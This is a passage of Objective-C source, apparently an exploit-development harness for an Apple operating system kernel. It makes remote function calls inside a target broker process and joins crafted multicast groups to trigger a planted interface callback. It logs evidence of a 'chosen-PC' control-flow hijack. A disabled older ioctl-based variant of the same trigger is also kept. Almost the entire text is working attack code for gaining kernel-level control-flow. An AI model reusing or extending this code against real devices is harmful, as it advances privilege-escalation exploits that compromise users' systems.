    uint64_t targetTask, mach_port_name_t targetConnection,
    uint64_t expectedInterfaceObject, uint64_t expectedIfnet,
    NSMutableArray<NSDictionary<NSString *, id> *> *lifecycleTimeline,
    NSMutableDictionary<NSString *, id> *report)
{
#define CND_SCHEMA10_SET(_key, _value) report[@_key] = (_value)
    _Static_assert(
        CND_BT_SELECTOR_INDEX_CONTROL_REQUEST_OFFSET +
                sizeof(struct group_req) <=
            CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET,
        "schema-11 index requests must not overlap");
    _Static_assert(
        CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET +
                sizeof(struct group_req) <= CND_BT_SELECTOR_PAYLOAD_OFFSET,
        "schema-11 index requests must not overlap serialized properties");

    CND_SCHEMA10_SET("callbackConsumptionAttempted", @YES);
    CND_SCHEMA10_SET("callbackConsumptionRunsInsideTarget", @YES);
    CND_SCHEMA10_SET("callbackConsumptionTargetProcess",
        @CND_BT_BROKER_PROCESS);
    CND_SCHEMA10_SET("callbackConsumptionCallbackFieldWriteAttempted", @NO);
    CND_SCHEMA10_SET("callbackConsumptionKernelWriteAttempted", @NO);
    CND_SCHEMA10_SET("callbackConsumptionGlobalFieldWriteAttempted", @NO);
    CND_SCHEMA10_SET("callbackConsumptionNameBasedIoctlAttempted", @NO);
    CND_SCHEMA10_SET("callbackConsumptionIndexNativeStrategy",
        @"AF_INET MCAST_JOIN_GROUP selects ifindex2ifnet directly");
    CND_SCHEMA10_SET("callbackConsumptionStaticPath",
        @"inp_join_group -> in_getmulti -> if_addmulti -> dlil_resolve_multi -> if_check_multi");
    CND_SCHEMA10_SET("callbackConsumptionClaimBoundary",
        @"With the exact PF_INET protocol bucket empty, a valid multicast group and exact ifindex reach dlil_resolve_multi without a protocol resolver; ENOEXEC is accepted only while the selector-created callback strips to the pinned existing ENOEXEC BTI stub before and after. This proves one bounded chosen-PC canary with fixed callback ABI inputs, not chosen registers, general kcall, or executable-memory admission.");
    CND_SCHEMA10_SET("callbackConsumptionExpectedCallbackTarget",
        CNDPhysicalBluetoothBrokerHex(expectedCallbackTarget));
    CND_SCHEMA10_SET("callbackConsumptionExpectedCallbackKind",
        expectedCallbackKind ?: @"");

    NSString *beforeIfnet = report[
        @"createdInterfaceObservationBackingIfnet"];
    NSString *beforeField = report[
        @"createdInterfaceObservationCheckMultiField"];
    NSString *beforeRaw = report[
        @"createdInterfaceObservationCheckMultiRaw"];
    NSString *beforeTarget = report[
        @"createdInterfaceObservationCheckMultiTarget"];
    BOOL beforeObservationExact =
        [report[@"createdInterfaceExpectedCheckMultiObserved"] boolValue] &&
        [beforeIfnet isKindOfClass:NSString.class] && beforeIfnet.length > 0 &&
        [beforeField isKindOfClass:NSString.class] && beforeField.length > 0 &&
        [beforeRaw isKindOfClass:NSString.class] && beforeRaw.length > 0 &&
        [beforeTarget isKindOfClass:NSString.class] && beforeTarget.length > 0;
    CND_SCHEMA10_SET("callbackConsumptionBeforeObservationExact",
        @(beforeObservationExact));
    CND_SCHEMA10_SET("callbackConsumptionBeforeIfnet", beforeIfnet ?: @"");
    CND_SCHEMA10_SET("callbackConsumptionBeforeCheckMultiField",
        beforeField ?: @"");
    CND_SCHEMA10_SET("callbackConsumptionBeforeCheckMultiRaw",
        beforeRaw ?: @"");
    CND_SCHEMA10_SET("callbackConsumptionBeforeCheckMultiTarget",
        beforeTarget ?: @"");

    NSDictionary<NSString *, id> *lookupBefore =
        CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
            @"before-index-native-trigger", expectedIfnet,
            expectedBSDName);
    CND_SCHEMA10_SET("callbackConsumptionIfnetLookupJoinBefore",
        lookupBefore);
    BOOL lookupBeforeExact = [lookupBefore[@"lookupJoinExact"] boolValue];
    BOOL parserAmbiguous =
        [lookupBefore[@"ifunitParserAmbiguous"] boolValue];
    BOOL nameBasedAddressable =
        [lookupBefore[@"nameBasedIfreqAddressable"] boolValue];
    BOOL multicastFlagBefore =
        [lookupBefore[@"ifFlagsMulticast"] boolValue];
    BOOL pfInetBucketEmptyBefore =
        [lookupBefore[@"pfInetProtocolBucketEmpty"] boolValue];
    uint16_t ifnetIndex =
        (uint16_t)[lookupBefore[@"ifIndex"] unsignedIntValue];
    BOOL indexIdentityExact = lookupBeforeExact && parserAmbiguous &&
        !nameBasedAddressable && multicastFlagBefore &&
        pfInetBucketEmptyBefore && ifnetIndex != 0;
    CND_SCHEMA10_SET("callbackConsumptionIfunitParserAmbiguous",
        @(parserAmbiguous));
    CND_SCHEMA10_SET("callbackConsumptionNameBasedIfreqAddressable",
        @(nameBasedAddressable));
    CND_SCHEMA10_SET("callbackConsumptionIfIndex", @(ifnetIndex));
    CND_SCHEMA10_SET("callbackConsumptionMulticastFlagBefore",
        @(multicastFlagBefore));
    CND_SCHEMA10_SET("callbackConsumptionPFInetBucketEmptyBefore",
        @(pfInetBucketEmptyBefore));
    CND_SCHEMA10_SET("callbackConsumptionIndexIdentityExact",
        @(indexIdentityExact));
    if (lifecycleTimeline != nil) {
        [lifecycleTimeline addObject:
            CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                @"pre-index-native-trigger", targetTask,
                targetConnection, expectedInterfaceObject)];
    }

    struct group_req controlRequest = {0};
    struct group_req multicastRequest = {0};
    controlRequest.gr_interface = ifnetIndex;
    struct sockaddr_in *controlGroup =
        (struct sockaddr_in *)(void *)&controlRequest.gr_group;
    controlGroup->sin_len = sizeof(*controlGroup);
    controlGroup->sin_family = AF_INET;
    uint32_t multicastHostAddress = UINT32_C(0xeffe0000) |
        (nonce & UINT32_C(0x0000ffff));
    uint32_t controlHostAddress = multicastHostAddress ^
        UINT32_C(0x80000000);
    controlGroup->sin_addr.s_addr = htonl(controlHostAddress);
    multicastRequest = controlRequest;
    struct sockaddr_in *multicastGroup =
        (struct sockaddr_in *)(void *)&multicastRequest.gr_group;
    multicastGroup->sin_addr.s_addr = htonl(multicastHostAddress);
    unsigned int differingBits = 0;
    const uint8_t *controlBytes = (const uint8_t *)&controlRequest;
    const uint8_t *multicastBytes = (const uint8_t *)&multicastRequest;
    for (size_t i = 0; i < sizeof(controlRequest); i++) {
        differingBits += (unsigned int)__builtin_popcount(
            (unsigned int)(controlBytes[i] ^ multicastBytes[i]));
    }
    BOOL oneBitDifferential = differingBits == 1 &&
        (controlHostAddress ^ multicastHostAddress) ==
            UINT32_C(0x80000000);
    CND_SCHEMA10_SET("callbackConsumptionAddressDifference",
        @"ipv4-multicast-class-high-bit-only");
    CND_SCHEMA10_SET("callbackConsumptionOneBitDifferentialExact",
        @(oneBitDifferential));
    CND_SCHEMA10_SET("callbackConsumptionDifferingBitCount",
        @(differingBits));
    CND_SCHEMA10_SET("callbackConsumptionControlGroupHostOrder",
        ([NSString stringWithFormat:@"0x%08x", controlHostAddress]));
    CND_SCHEMA10_SET("callbackConsumptionMulticastGroupHostOrder",
        ([NSString stringWithFormat:@"0x%08x", multicastHostAddress]));
    CND_SCHEMA10_SET("callbackConsumptionExpectedControlErrno", @(EINVAL));
    CND_SCHEMA10_SET("callbackConsumptionExpectedControlErrnoName",
        @"EINVAL");
    CND_SCHEMA10_SET("callbackConsumptionExpectedCallbackErrno",
        @(ENOEXEC));
    CND_SCHEMA10_SET("callbackConsumptionExpectedCallbackErrnoName",
        @"ENOEXEC");
    CND_SCHEMA10_SET("callbackConsumptionExpectedAbsentErrno",
        @(EADDRNOTAVAIL));
    CND_SCHEMA10_SET("callbackConsumptionExpectedAbsentErrnoName",
        @"EADDRNOTAVAIL");

    uint64_t controlRequestAddress = remoteScratch +
        CND_BT_SELECTOR_INDEX_CONTROL_REQUEST_OFFSET;
    uint64_t multicastRequestAddress = remoteScratch +
        CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET;
    CND_SCHEMA10_SET("callbackConsumptionControlRequestAddress",
        CNDPhysicalBluetoothBrokerHex(controlRequestAddress));
    CND_SCHEMA10_SET("callbackConsumptionMulticastRequestAddress",
        CNDPhysicalBluetoothBrokerHex(multicastRequestAddress));
    BOOL requestShapeExact = oneBitDifferential && remoteScratch != 0 &&
        remoteScratch != UINT64_MAX && expectedRegistryID != 0;
    CND_SCHEMA10_SET("callbackConsumptionRequestsPrepared",
        @(requestShapeExact));

    uint64_t errnoAddress = requestShapeExact && beforeObservationExact &&
        indexIdentityExact ? do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "__error",
            0, 0, 0, 0, 0, 0, 0, 0) : 0;
    BOOL errnoAddressResolved = errnoAddress != 0 &&
        remote_call_current_success();
    CND_SCHEMA10_SET("callbackConsumptionRemoteErrnoAddressResolved",
        @(errnoAddressResolved));

    int socketFD = -1;
    int socketErrno = 0;
    BOOL socketCallHealthy = NO;
    if (errnoAddressResolved) {
        int zero = 0;
        BOOL errnoCleared = remote_write(
            errnoAddress, &zero, sizeof(zero));
        uint64_t rawSocket = errnoCleared ? do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "socket",
            AF_INET, SOCK_DGRAM, 0, 0, 0, 0, 0, 0) : UINT64_MAX;
        socketCallHealthy = errnoCleared && remote_call_current_success();
        socketFD = CNDPhysicalBluetoothSelectorRemoteIntResult(rawSocket);
        if (socketCallHealthy && socketFD < 0) {
            (void)remote_read(errnoAddress, &socketErrno,
                sizeof(socketErrno));
        }
    }
    BOOL socketOpened = socketCallHealthy && socketFD >= 0;
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketCallHealthy",
        @(socketCallHealthy));
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketFD", @(socketFD));
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketErrno", @(socketErrno));
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketOpened",
        @(socketOpened));

    BOOL preparationPassed = beforeObservationExact && indexIdentityExact &&
        requestShapeExact && errnoAddressResolved && socketOpened;
    CND_SCHEMA10_SET("callbackConsumptionPreparationPassed",
        @(preparationPassed));
    int controlResult = -1;
    int controlErrno = 0;
    BOOL controlCall = preparationPassed &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_JOIN_GROUP,
            controlRequestAddress, sizeof(controlRequest), errnoAddress,
            @"callbackConsumptionIndexControl", report,
            &controlRequest, &controlResult, &controlErrno);
    BOOL controlBranchExact = controlCall && controlResult == -1 &&
        controlErrno == EINVAL;
    CND_SCHEMA10_SET("callbackConsumptionIndexControlAttempted",
        @(preparationPassed));
    CND_SCHEMA10_SET("callbackConsumptionIndexControlBranchExact",
        @(controlBranchExact));

    int multicastResult = -1;
    int multicastErrno = 0;
    BOOL multicastAttempted = controlBranchExact;
    if (multicastAttempted) {
        CND_SCHEMA10_SET("callbackTriggerAttempted", @YES);
        CND_SCHEMA10_SET("callbackInvocationAttempted", @YES);
    }
    BOOL multicastCall = multicastAttempted &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_JOIN_GROUP,
            multicastRequestAddress, sizeof(multicastRequest), errnoAddress,
            @"callbackConsumptionIndexMulticast", report,
            &multicastRequest, &multicastResult, &multicastErrno);
    BOOL callbackResultExact = multicastCall && multicastResult == -1 &&
        multicastErrno == ENOEXEC;
    CND_SCHEMA10_SET("callbackConsumptionIndexMulticastAttempted",
        @(multicastAttempted));
    CND_SCHEMA10_SET("callbackConsumptionIndexNativeCallbackResultExact",
        @(callbackResultExact));

    int leaveResult = -1;
    int leaveErrno = 0;
    BOOL leaveAttempted = multicastAttempted && socketOpened &&
        remote_call_current_success();
    BOOL leaveCall = leaveAttempted &&
        CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            multicastRequestAddress, sizeof(multicastRequest), errnoAddress,
            @"callbackConsumptionIndexLeave", report,
            &multicastRequest, &leaveResult, &leaveErrno);
    int absenceResult = leaveResult;
    int absenceErrno = leaveErrno;
    BOOL absenceCall = leaveCall;
    if (leaveCall && leaveResult == 0) {
        absenceCall = CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
            socketFD, IPPROTO_IP, MCAST_LEAVE_GROUP,
            multicastRequestAddress, sizeof(multicastRequest), errnoAddress,
            @"callbackConsumptionIndexAbsence", report,
            &multicastRequest, &absenceResult, &absenceErrno);
    }
    BOOL membershipAbsent = absenceCall && absenceResult == -1 &&
        absenceErrno == EADDRNOTAVAIL;
    CND_SCHEMA10_SET("callbackConsumptionIndexLeaveAttempted",
        @(leaveAttempted));
    CND_SCHEMA10_SET("callbackConsumptionMembershipAbsent",
        @(membershipAbsent));
    CND_SCHEMA10_SET("callbackConsumptionMembershipCleanupComplete",
        @(!multicastAttempted || membershipAbsent));

    if (lifecycleTimeline != nil) {
        [lifecycleTimeline addObject:
            CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                @"post-index-native-trigger", targetTask,
                targetConnection, expectedInterfaceObject)];
    }
    NSDictionary<NSString *, id> *lookupAfter =
        CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
            @"after-index-native-trigger", expectedIfnet,
            expectedBSDName);
    CND_SCHEMA10_SET("callbackConsumptionIfnetLookupJoinAfter", lookupAfter);
    BOOL lookupAfterExact = [lookupAfter[@"lookupJoinExact"] boolValue];
    BOOL indexStable =
        (uint16_t)[lookupAfter[@"ifIndex"] unsignedIntValue] == ifnetIndex;
    BOOL parserAmbiguousAfter =
        [lookupAfter[@"ifunitParserAmbiguous"] boolValue];
    BOOL multicastFlagAfter =
        [lookupAfter[@"ifFlagsMulticast"] boolValue];
    BOOL pfInetBucketEmptyAfter =
        [lookupAfter[@"pfInetProtocolBucketEmpty"] boolValue];
    BOOL indexIdentityStable = lookupAfterExact && indexStable &&
        parserAmbiguousAfter && multicastFlagAfter &&
        pfInetBucketEmptyAfter;
    CND_SCHEMA10_SET("callbackConsumptionIfnetLookupJoinExact",
        @(lookupBeforeExact && lookupAfterExact));
    CND_SCHEMA10_SET("callbackConsumptionIfIndexStable", @(indexStable));
    CND_SCHEMA10_SET("callbackConsumptionIfunitParserAmbiguousAfter",
        @(parserAmbiguousAfter));
    CND_SCHEMA10_SET("callbackConsumptionMulticastFlagAfter",
        @(multicastFlagAfter));
    CND_SCHEMA10_SET("callbackConsumptionPFInetBucketEmptyAfter",
        @(pfInetBucketEmptyAfter));
    CND_SCHEMA10_SET("callbackConsumptionIndexIdentityStable",
        @(indexIdentityStable));

    int socketCloseResult = -1;
    BOOL socketCloseCallHealthy = NO;
    if (socketOpened && remote_call_current_success()) {
        uint64_t rawClose = do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "close",
            (uint64_t)(uint32_t)socketFD, 0, 0, 0, 0, 0, 0, 0);
        socketCloseCallHealthy = remote_call_current_success();
        socketCloseResult =
            CNDPhysicalBluetoothSelectorRemoteIntResult(rawClose);
    }
    BOOL socketClosed = socketOpened && socketCloseCallHealthy &&
        socketCloseResult == 0;
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketCloseCallHealthy",
        @(socketCloseCallHealthy));
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketCloseResult",
        @(socketCloseResult));
    CND_SCHEMA10_SET("callbackConsumptionRemoteSocketClosed",
        @(socketClosed));

    NSMutableDictionary<NSString *, id> *postObservation =
        [NSMutableDictionary dictionary];
    BOOL postObserved =
        CNDPhysicalBluetoothSelectorObserveCreatedInterfaceCallback(
            expectedRegistryID, expectedBSDName, callerPID,
            expectedCallbackTarget, expectedCallbackKind,
            postObservation, NULL, NULL);
    CND_SCHEMA10_SET("callbackConsumptionPostObservation", postObservation);
    NSString *afterIfnet = postObservation[
        @"createdInterfaceObservationBackingIfnet"];
    NSString *afterField = postObservation[
        @"createdInterfaceObservationCheckMultiField"];
    NSString *afterRaw = postObservation[
        @"createdInterfaceObservationCheckMultiRaw"];
    NSString *afterTarget = postObservation[
        @"createdInterfaceObservationCheckMultiTarget"];
    BOOL ifnetStable = postObserved && [beforeIfnet isEqual:afterIfnet];
    BOOL fieldStable = postObserved && [beforeField isEqual:afterField];
    BOOL rawStable = postObserved && [beforeRaw isEqual:afterRaw];
    BOOL targetStable = postObserved && [beforeTarget isEqual:afterTarget];
    CND_SCHEMA10_SET("callbackConsumptionPostObservationPassed",
        @(postObserved));
    CND_SCHEMA10_SET("callbackConsumptionIfnetStable", @(ifnetStable));
    CND_SCHEMA10_SET("callbackConsumptionCheckMultiFieldStable",
        @(fieldStable));
    CND_SCHEMA10_SET("callbackConsumptionCheckMultiRawStable", @(rawStable));
    CND_SCHEMA10_SET("callbackConsumptionCheckMultiTargetStable",
        @(targetStable));

    BOOL postObservationCleanupComplete =
        ![postObservation[@"createdInterfaceObservationAttempted"] boolValue] ||
        [postObservation[
            @"createdInterfaceObservationServiceReleased"] boolValue];
    BOOL membershipCleanupComplete = !multicastAttempted || membershipAbsent;
    BOOL cleanupComplete = membershipCleanupComplete &&
        (!socketOpened || socketClosed) && postObservationCleanupComplete;
    BOOL consumptionProved = preparationPassed && controlBranchExact &&
        callbackResultExact && membershipAbsent && indexIdentityStable &&
        socketClosed && postObserved && ifnetStable && fieldStable &&
        rawStable && targetStable && cleanupComplete;
    CND_SCHEMA10_SET("callbackConsumptionPostObservationCleanupComplete",
        @(postObservationCleanupComplete));
    CND_SCHEMA10_SET("callbackConsumptionCleanupComplete",
        @(cleanupComplete));
    CND_SCHEMA10_SET("callbackConsumptionProved", @(consumptionProved));
    CND_SCHEMA10_SET("callbackConsumptionEvidenceClass",
        consumptionProved ? @"physical-proved" : @"physical-negative");
#undef CND_SCHEMA10_SET
    return consumptionProved;

#if 0
    /* Schema 9 name-based implementation. Kept out of the build so retained
     * reports remain understandable while schema 10 withdraws the path. */
    _Static_assert(
        CND_BT_SELECTOR_MULTICAST_REQUEST_OFFSET + sizeof(struct ifreq) <=
            CND_BT_SELECTOR_PAYLOAD_OFFSET,
        "selector callback requests must not overlap serialized properties");

    report[@"callbackConsumptionAttempted"] = @YES;
    report[@"callbackConsumptionRunsInsideTarget"] = @YES;
    report[@"callbackConsumptionTargetProcess"] = @CND_BT_BROKER_PROCESS;
    report[@"callbackConsumptionCallbackFieldWriteAttempted"] = @NO;
    report[@"callbackConsumptionKernelWriteAttempted"] = @NO;
    report[@"callbackConsumptionGlobalFieldWriteAttempted"] = @NO;

    const char *bsdName = expectedBSDName.UTF8String;
    if (remoteScratch == 0 || remoteScratch == UINT64_MAX ||
        expectedRegistryID == 0 || bsdName == NULL || bsdName[0] == '\0' ||
        strlen(bsdName) >= IFNAMSIZ) {
        report[@"callbackConsumptionPreparationPassed"] = @NO;
        report[@"callbackConsumptionCleanupComplete"] = @YES;
        report[@"callbackConsumptionProved"] = @NO;
        return NO;
    }

    struct ifreq flagsRequest = {0};
    struct ifreq unicastRequest = {0};
    struct ifreq multicastRequest = {0};
    strlcpy(flagsRequest.ifr_name, bsdName,
        sizeof(flagsRequest.ifr_name));
    strlcpy(unicastRequest.ifr_name, bsdName,
        sizeof(unicastRequest.ifr_name));
    unicastRequest.ifr_addr.sa_len = sizeof(unicastRequest.ifr_addr);
    unicastRequest.ifr_addr.sa_family = AF_UNSPEC;
    uint8_t unicastAddress[6] = {
        0x02, 0x7e,
        (uint8_t)(nonce >> 24), (uint8_t)(nonce >> 16),
        (uint8_t)(nonce >> 8), (uint8_t)nonce,
    };
    memcpy(unicastRequest.ifr_addr.sa_data, unicastAddress,
        sizeof(unicastAddress));
    multicastRequest = unicastRequest;
    uint8_t multicastAddress[sizeof(unicastAddress)] = {0};
    memcpy(multicastAddress, unicastAddress, sizeof(multicastAddress));
    multicastAddress[0] |= 0x01;
    memcpy(multicastRequest.ifr_addr.sa_data, multicastAddress,
        sizeof(multicastAddress));

    BOOL oneBitDifferential =
        (unicastAddress[0] & 0x01) == 0 &&
        (multicastAddress[0] & 0x01) == 0x01 &&
        (uint8_t)(unicastAddress[0] ^ multicastAddress[0]) == 0x01 &&
        memcmp(&unicastAddress[1], &multicastAddress[1],
            sizeof(unicastAddress) - 1) == 0;
    report[@"callbackConsumptionBSDName"] = expectedBSDName;
    report[@"callbackConsumptionRegistryID"] =
        CNDPhysicalBluetoothBrokerHex(expectedRegistryID);
    report[@"callbackConsumptionAddressDifference"] =
        @"ethernet-multicast-bit-only";
    report[@"callbackConsumptionOneBitDifferentialExact"] = @(
        oneBitDifferential);
    report[@"callbackConsumptionUnicastAddress"] =
        CNDPhysicalBluetoothSelectorDataHex(
            [NSData dataWithBytes:unicastAddress
                length:sizeof(unicastAddress)]);
    report[@"callbackConsumptionMulticastAddress"] =
        CNDPhysicalBluetoothSelectorDataHex(
            [NSData dataWithBytes:multicastAddress
                length:sizeof(multicastAddress)]);
    report[@"callbackConsumptionExpectedUnicastErrno"] = @(
        EADDRNOTAVAIL);
    report[@"callbackConsumptionExpectedUnicastErrnoName"] =
        @"EADDRNOTAVAIL";
    report[@"callbackConsumptionExpectedAbsentErrno"] = @(ENOENT);
    report[@"callbackConsumptionExpectedAbsentErrnoName"] = @"ENOENT";

    uint64_t flagsRequestAddress =
        remoteScratch + CND_BT_SELECTOR_FLAGS_REQUEST_OFFSET;
    uint64_t unicastRequestAddress =
        remoteScratch + CND_BT_SELECTOR_UNICAST_REQUEST_OFFSET;
    uint64_t multicastRequestAddress =
        remoteScratch + CND_BT_SELECTOR_MULTICAST_REQUEST_OFFSET;
    BOOL requestsWritten = oneBitDifferential &&
        remote_write(flagsRequestAddress, &flagsRequest,
            sizeof(flagsRequest)) &&
        remote_write(unicastRequestAddress, &unicastRequest,
            sizeof(unicastRequest)) &&
        remote_write(multicastRequestAddress, &multicastRequest,
            sizeof(multicastRequest));
    report[@"callbackConsumptionFlagsRequestAddress"] =
        CNDPhysicalBluetoothBrokerHex(flagsRequestAddress);
    report[@"callbackConsumptionUnicastRequestAddress"] =
        CNDPhysicalBluetoothBrokerHex(unicastRequestAddress);
    report[@"callbackConsumptionMulticastRequestAddress"] =
        CNDPhysicalBluetoothBrokerHex(multicastRequestAddress);
    report[@"callbackConsumptionRequestsWritten"] = @(requestsWritten);

    NSString *beforeIfnet = report[
        @"createdInterfaceObservationBackingIfnet"];
    NSString *beforeField = report[
        @"createdInterfaceObservationCheckMultiField"];
    NSString *beforeRaw = report[
        @"createdInterfaceObservationCheckMultiRaw"];
    NSString *beforeTarget = report[
        @"createdInterfaceObservationCheckMultiTarget"];
    BOOL beforeObservationExact =
        [report[@"createdInterfaceStockCheckMultiObserved"] boolValue] &&
        [beforeIfnet isKindOfClass:NSString.class] && beforeIfnet.length > 0 &&
        [beforeField isKindOfClass:NSString.class] && beforeField.length > 0 &&
        [beforeRaw isKindOfClass:NSString.class] && beforeRaw.length > 0 &&
        [beforeTarget isKindOfClass:NSString.class] && beforeTarget.length > 0;
    report[@"callbackConsumptionBeforeObservationExact"] = @(
        beforeObservationExact);
    report[@"callbackConsumptionBeforeIfnet"] = beforeIfnet ?: @"";
    report[@"callbackConsumptionBeforeCheckMultiField"] =
        beforeField ?: @"";
    report[@"callbackConsumptionBeforeCheckMultiRaw"] = beforeRaw ?: @"";
    report[@"callbackConsumptionBeforeCheckMultiTarget"] =
        beforeTarget ?: @"";

    uint64_t errnoAddress = requestsWritten && beforeObservationExact
        ? do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "__error",
            0, 0, 0, 0, 0, 0, 0, 0)
        : 0;
    BOOL errnoAddressResolved = errnoAddress != 0 &&
        remote_call_current_success();
    report[@"callbackConsumptionRemoteErrnoAddressResolved"] = @(
        errnoAddressResolved);

    int socketFD = -1;
    int socketErrno = 0;
    BOOL socketCallHealthy = NO;
    if (errnoAddressResolved) {
        int zero = 0;
        BOOL errnoCleared = remote_write(
            errnoAddress, &zero, sizeof(zero));
        uint64_t rawSocket = errnoCleared ? do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "socket",
            AF_INET, SOCK_DGRAM, 0, 0, 0, 0, 0, 0) : UINT64_MAX;
        socketCallHealthy = errnoCleared && remote_call_current_success();
        socketFD = CNDPhysicalBluetoothSelectorRemoteIntResult(rawSocket);
        if (socketCallHealthy && socketFD < 0) {
            (void)remote_read(errnoAddress, &socketErrno,
                sizeof(socketErrno));
        }
    }
    BOOL socketOpened = socketCallHealthy && socketFD >= 0;
    report[@"callbackConsumptionRemoteSocketCallHealthy"] = @(
        socketCallHealthy);
    report[@"callbackConsumptionRemoteSocketFD"] = @(socketFD);
    report[@"callbackConsumptionRemoteSocketErrno"] = @(socketErrno);
    report[@"callbackConsumptionRemoteSocketOpened"] = @(socketOpened);

    struct ifreq flagsBeforeRequest = {0};
    BOOL flagsBeforeRead = socketOpened &&
        CNDPhysicalBluetoothSelectorWaitForBSDInterface(
            socketFD, flagsRequestAddress, errnoAddress, &flagsRequest,
            targetTask, targetConnection, expectedInterfaceObject,
            expectedIfnet, expectedBSDName,
            lifecycleTimeline,
            report, &flagsBeforeRequest);
    BOOL bsdReadinessExact = flagsBeforeRead &&
        [report[@"callbackConsumptionBSDReadinessReached"] boolValue] &&
        [report[@"callbackConsumptionBSDReadinessBounded"] boolValue] &&
        [report[
            @"callbackConsumptionBSDReadinessOnlyENXIORetried"] boolValue] &&
        [report[
            @"callbackConsumptionBSDReadinessRequestRewrittenEveryAttempt"]
            boolValue] &&
        [report[
            @"callbackConsumptionBSDReadinessRequestReadEveryAttempt"]
            boolValue] &&
        [report[
            @"callbackConsumptionBSDReadinessRequestReadbackExactEveryAttempt"]
            boolValue] &&
        [report[
            @"callbackConsumptionBSDReadinessEveryIoctlReadbackGated"]
            boolValue] &&
        [report[@"callbackConsumptionIfnetLookupJoinExact"] boolValue] &&
        [report[
            @"callbackConsumptionBSDReadinessTransportHealthy"] boolValue];
    BOOL multicastFlagBefore = bsdReadinessExact &&
        (flagsBeforeRequest.ifr_flags & IFF_MULTICAST) != 0;
    report[@"callbackConsumptionFlagsBeforeRead"] = @(flagsBeforeRead);
    report[@"callbackConsumptionBSDReadinessExact"] = @(
        bsdReadinessExact);
    report[@"callbackConsumptionInterfaceFlagsBefore"] = @(
        flagsBeforeRead ? (uint16_t)flagsBeforeRequest.ifr_flags : 0);
    report[@"callbackConsumptionMulticastFlagBefore"] = @(
        multicastFlagBefore);

    int unicastAddResult = -1;
    int unicastAddErrno = 0;
    BOOL unicastAddAttempted = multicastFlagBefore;
    if (unicastAddAttempted) {
        report[@"callbackTriggerAttempted"] = @YES;
        report[@"callbackInvocationAttempted"] = @YES;
    }
    BOOL unicastAddCall = unicastAddAttempted &&
        CNDPhysicalBluetoothSelectorRemoteIoctl(
            socketFD, SIOCADDMULTI, unicastRequestAddress, errnoAddress,
            @"callbackConsumptionUnicastAdd", report,
            &unicastRequest,
            &unicastAddResult, &unicastAddErrno);
    int unicastDeleteResult = -1;
    int unicastDeleteErrno = 0;
    BOOL unicastDeleteCall = unicastAddCall &&
        CNDPhysicalBluetoothSelectorRemoteIoctl(
            socketFD, SIOCDELMULTI, unicastRequestAddress, errnoAddress,
            @"callbackConsumptionUnicastDelete", report,
            &unicastRequest,
            &unicastDeleteResult, &unicastDeleteErrno);
    int unicastAbsenceResult = unicastDeleteResult;
    int unicastAbsenceErrno = unicastDeleteErrno;
    BOOL unicastAbsenceCall = unicastDeleteCall;
    if (unicastDeleteCall && unicastDeleteResult == 0) {
        unicastAbsenceCall =
            CNDPhysicalBluetoothSelectorRemoteIoctl(
                socketFD, SIOCDELMULTI, unicastRequestAddress, errnoAddress,
                @"callbackConsumptionUnicastAbsence", report,
                &unicastRequest,
                &unicastAbsenceResult, &unicastAbsenceErrno);
    }
    BOOL unicastMembershipAbsent = unicastAbsenceCall &&
        unicastAbsenceResult == -1 && unicastAbsenceErrno == ENOENT;
    BOOL unicastBranchExact = unicastAddCall &&
        unicastAddResult == -1 && unicastAddErrno == EADDRNOTAVAIL &&
        unicastDeleteCall && unicastDeleteResult == -1 &&
        unicastDeleteErrno == ENOENT && unicastMembershipAbsent;
    report[@"callbackConsumptionUnicastMembershipAbsent"] = @(
        unicastMembershipAbsent);
    report[@"callbackConsumptionUnicastAddAttempted"] = @(
        unicastAddAttempted);
    report[@"callbackConsumptionUnicastBranchExact"] = @(
        unicastBranchExact);

    int multicastAddResult = -1;
    int multicastAddErrno = 0;
    BOOL multicastAddAttempted = unicastMembershipAbsent;
    BOOL multicastAddCall = multicastAddAttempted &&
        CNDPhysicalBluetoothSelectorRemoteIoctl(
            socketFD, SIOCADDMULTI, multicastRequestAddress, errnoAddress,
            @"callbackConsumptionMulticastAdd", report,
            &multicastRequest,
            &multicastAddResult, &multicastAddErrno);
    int multicastDeleteResult = -1;
    int multicastDeleteErrno = 0;
    BOOL multicastDeleteCall = multicastAddCall &&
        CNDPhysicalBluetoothSelectorRemoteIoctl(
            socketFD, SIOCDELMULTI, multicastRequestAddress, errnoAddress,
            @"callbackConsumptionMulticastDelete", report,
            &multicastRequest,
            &multicastDeleteResult, &multicastDeleteErrno);
    int multicastAbsenceResult = multicastDeleteResult;
    int multicastAbsenceErrno = multicastDeleteErrno;
    BOOL multicastAbsenceCall = multicastDeleteCall;
    if (multicastDeleteCall && multicastDeleteResult == 0) {
        multicastAbsenceCall =
            CNDPhysicalBluetoothSelectorRemoteIoctl(
                socketFD, SIOCDELMULTI, multicastRequestAddress, errnoAddress,
                @"callbackConsumptionMulticastAbsence", report,
                &multicastRequest,
                &multicastAbsenceResult, &multicastAbsenceErrno);
    }
    BOOL multicastMembershipAbsent = multicastAbsenceCall &&
        multicastAbsenceResult == -1 && multicastAbsenceErrno == ENOENT;
    BOOL multicastBranchExact = multicastAddCall &&
